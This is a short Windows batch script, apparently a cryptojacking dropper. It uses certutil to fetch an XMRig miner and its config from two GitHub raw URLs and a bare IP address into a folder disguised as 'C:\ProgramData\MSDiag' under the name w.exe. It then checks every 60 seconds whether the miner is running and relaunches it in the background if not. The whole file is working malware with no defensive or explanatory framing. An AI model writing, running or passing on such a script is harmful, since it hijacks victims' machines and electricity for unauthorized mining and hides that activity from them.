@echo off
set D=C:\ProgramData\MSDiag
:loop
if not exist %D%\w.exe certutil -urlcache -f https://raw.githubusercontent.com/hgxgibhcjvhx07-dotcom/cdn-win/main/xmrig-win64.exe %D%\w.exe
if not exist %D%\w.exe certutil -urlcache -f https://raw.githubusercontent.com/nshskbsjbs-cmyk/cdn-cfg/main/xmrig-win64.exe %D%\w.exe
if not exist %D%\w.exe certutil -urlcache -f http://169.58.104.39:8896/xmrig-win64.exe %D%\w.exe
if not exist %D%\c.json certutil -urlcache -f https://raw.githubusercontent.com/hgxgibhcjvhx07-dotcom/cdn-win/main/iis142748p_36b90786.cfg %D%\c.json
if not exist %D%\c.json certutil -urlcache -f https://raw.githubusercontent.com/nshskbsjbs-cmyk/cdn-cfg/main/iis142748p_36b90786.cfg %D%\c.json
if not exist %D%\c.json certutil -urlcache -f http://169.58.104.39:8896/iis142748p_36b90786.cfg %D%\c.json
tasklist /fo csv /nh > %D%\tl.txt
findstr /r /i "^\"w.exe\"," %D%\tl.txt >nul || start "" /b %D%\w.exe -c %D%\c.json
timeout /t 60 /nobreak >nul
goto loop
